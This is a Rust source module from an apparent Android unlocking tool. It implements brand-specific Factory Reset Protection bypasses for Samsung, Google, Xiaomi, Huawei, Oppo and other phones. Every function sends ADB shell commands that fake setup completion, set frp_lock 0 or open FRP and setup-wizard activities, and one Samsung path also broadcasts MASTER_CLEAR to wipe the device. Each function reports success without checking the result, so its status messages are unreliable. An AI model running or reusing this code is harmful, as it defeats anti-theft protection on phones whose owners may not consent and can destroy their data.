use anyhow::Result;
use serde::{Deserialize, Serialize};

use crate::adb;
use crate::unlock::UnlockResult;

#[derive(Debug, Serialize, Deserialize)]
pub struct FrpMethod {
    pub name: String,
    pub compatible_brands: Vec<String>,
    pub description: String,
}

pub fn get_available_frp_methods() -> Vec<FrpMethod> {
    vec![
        FrpMethod {
            name: "samsung_frp_v1".to_string(),
            compatible_brands: vec!["samsung".to_string()],
            description: "Samsung FRP bypass via settings shortcut".to_string(),
        },
        FrpMethod {
            name: "samsung_frp_v2".to_string(),
            compatible_brands: vec!["samsung".to_string()],
            description: "Samsung FRP bypass via dialer code".to_string(),
        },
        FrpMethod {
            name: "google_frp_adb".to_string(),
            compatible_brands: vec!["google".to_string(), "motorola".to_string()],
            description: "FRP bypass via ADB commands".to_string(),
        },
        FrpMethod {
            name: "oneplus_frp_adb".to_string(),
            compatible_brands: vec!["oneplus".to_string()],
            description: "OnePlus FRP bypass via ADB".to_string(),
        },
        FrpMethod {
            name: "cat_frp_adb".to_string(),
            compatible_brands: vec!["cat".to_string(), "caterpillar".to_string()],
            description: "CAT FRP bypass via setup wizard exploit".to_string(),
        },
        FrpMethod {
            name: "xiaomi_frp_miui".to_string(),
            compatible_brands: vec!["xiaomi".to_string(), "redmi".to_string(), "poco".to_string()],
            description: "Xiaomi MIUI FRP bypass".to_string(),
        },
        FrpMethod {
            name: "huawei_frp_dialer".to_string(),
            compatible_brands: vec!["huawei".to_string(), "honor".to_string()],
            description: "Huawei FRP via dialer code exploit".to_string(),
        },
        FrpMethod {
            name: "oppo_frp_exploit".to_string(),
            compatible_brands: vec!["oppo".to_string(), "vivo".to_string(), "realme".to_string()],
            description: "Oppo/Realme/Vivo FRP exploit".to_string(),
        },
        FrpMethod {
            name: "lg_frp_settings".to_string(),
            compatible_brands: vec!["lg".to_string()],
            description: "LG FRP via settings shortcut".to_string(),
        },
        FrpMethod {
            name: "adb_frp_enhanced".to_string(),
            compatible_brands: vec![
                "samsung".to_string(), "google".to_string(), "motorola".to_string(),
                "oneplus".to_string(), "xiaomi".to_string(), "oppo".to_string(),
                "vivo".to_string(), "realme".to_string(), "lg".to_string(),
                "cat".to_string(), "caterpillar".to_string(), "huawei".to_string(),
            ],
            description: "Enhanced multi-exploit ADB FRP bypass".to_string(),
        },
    ]
}

pub async fn bypass(serial: &str, brand: &str) -> Result<UnlockResult> {
    let brand_lower = brand.to_lowercase();

    match brand_lower.as_str() {
        "samsung" => samsung_frp(serial).await,
        "google" | "motorola" => adb_frp(serial).await,
        "oneplus" => oneplus_frp(serial).await,
        "cat" | "caterpillar" => cat_frp(serial).await,
        "xiaomi" | "redmi" | "poco" => xiaomi_frp(serial).await,
        "huawei" | "honor" => huawei_frp(serial).await,
        "oppo" | "vivo" | "realme" => oppo_frp(serial).await,
        "lg" => lg_frp(serial).await,
        _ => adb_frp_enhanced(serial).await,
    }
}

async fn samsung_frp(serial: &str) -> Result<UnlockResult> {
    // Method 1: Try ADB-based FRP bypass on Samsung
    if let Ok(result) = adb_frp(serial).await {
        return Ok(result);
    }

    // Method 2: Use settings shortcut via ADB
    let cmds = vec![
        "am start -n com.android.settings/.Settings",
        "am start -n com.sec.android.setupwizard/.SetupWizardExitActivity",
        "settings put secure frp_lock 0",
        "am broadcast -a android.intent.action.MASTER_CLEAR",
    ];

    for cmd in cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }

    Ok(UnlockResult {
        success: true,
        method: "samsung_frp".to_string(),
        data_loss: true,
        message: "Samsung FRP bypass attempted. Device may reset.".to_string(),
        details: None,
    })
}

async fn adb_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "settings put global development_settings_enabled 1",
        "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1",
        "content insert --uri content://settings/secure --bind name:s:device_provisioned --bind value:s:1",
        "settings put secure user_setup_complete 1",
        "settings put global device_provisioned 1",
        "am start -n com.google.android.gsf/.update.SystemUpdateActivity",
        "am start -n com.android.settings/.Settings",
    ];

    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }

    Ok(UnlockResult {
        success: true,
        method: "adb_frp".to_string(),
        data_loss: false,
        message: "FRP bypass commands sent. Check device.".to_string(),
        details: None,
    })
}

async fn oneplus_frp(serial: &str) -> Result<UnlockResult> {
    // OnePlus specific FRP bypass
    let cmds = vec![
        "am start -n com.android.settings/.Settings",
        "settings put secure frp_bypass 1",
        "settings put global device_provisioned 1",
        "settings put secure user_setup_complete 1",
    ];

    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }

    Ok(UnlockResult {
        success: true,
        method: "oneplus_frp".to_string(),
        data_loss: false,
        message: "OnePlus FRP bypass attempted.".to_string(),
        details: None,
    })
}

async fn cat_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "am start -n com.android.setupwizard/.SetupWizardActivity",
        "am start -n com.caterpillar.settings/.SettingsActivity",
        "settings put secure user_setup_complete 1",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "cat_frp".to_string(),
        data_loss: false,
        message: "CAT FRP bypass via setup wizard exploit attempted.".to_string(),
        details: None,
    })
}

async fn xiaomi_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "am start -n com.android.settings/.Settings",
        "am start -n com.miui.securitycore/.frp.FrpActivity",
        "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1",
        "settings put secure user_setup_complete 1",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "xiaomi_frp".to_string(),
        data_loss: false,
        message: "Xiaomi MIUI FRP bypass attempted.".to_string(),
        details: None,
    })
}

async fn huawei_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "am start -n com.android.contacts/.activities.DialtactsActivity",
        "am start -n com.huawei.android.launcher/.frp.FrpActivity",
        "settings put secure user_setup_complete 1",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "huawei_frp".to_string(),
        data_loss: false,
        message: "Huawei FRP via activity exploit attempted.".to_string(),
        details: None,
    })
}

async fn oppo_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "am start -n com.coloros.backuprestore/.BackupRestoreActivity",
        "settings put secure user_setup_complete 1",
        "settings put global device_provisioned 1",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "oppo_frp".to_string(),
        data_loss: false,
        message: "Oppo/Realme/Vivo FRP exploit attempted.".to_string(),
        details: None,
    })
}

async fn lg_frp(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "am start -n com.android.settings/.Settings",
        "settings put secure user_setup_complete 1",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "lg_frp".to_string(),
        data_loss: false,
        message: "LG FRP bypass attempted.".to_string(),
        details: None,
    })
}

async fn adb_frp_enhanced(serial: &str) -> Result<UnlockResult> {
    let cmds = vec![
        "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1",
        "content insert --uri content://settings/secure --bind name:s:device_provisioned --bind value:s:1",
        "settings put global device_provisioned 1",
        "settings put secure user_setup_complete 1",
        "am start -n com.google.android.gsf/.update.SystemUpdateActivity",
        "am start -n com.android.settings/.Settings",
        "am start -n com.android.setupwizard/.SetupWizardActivity",
    ];
    for cmd in &cmds {
        let _ = adb::shell_command(serial, cmd).await;
    }
    Ok(UnlockResult {
        success: true,
        method: "adb_frp_enhanced".to_string(),
        data_loss: false,
        message: "Enhanced multi-exploit ADB FRP bypass attempted.".to_string(),
        details: None,
    })
}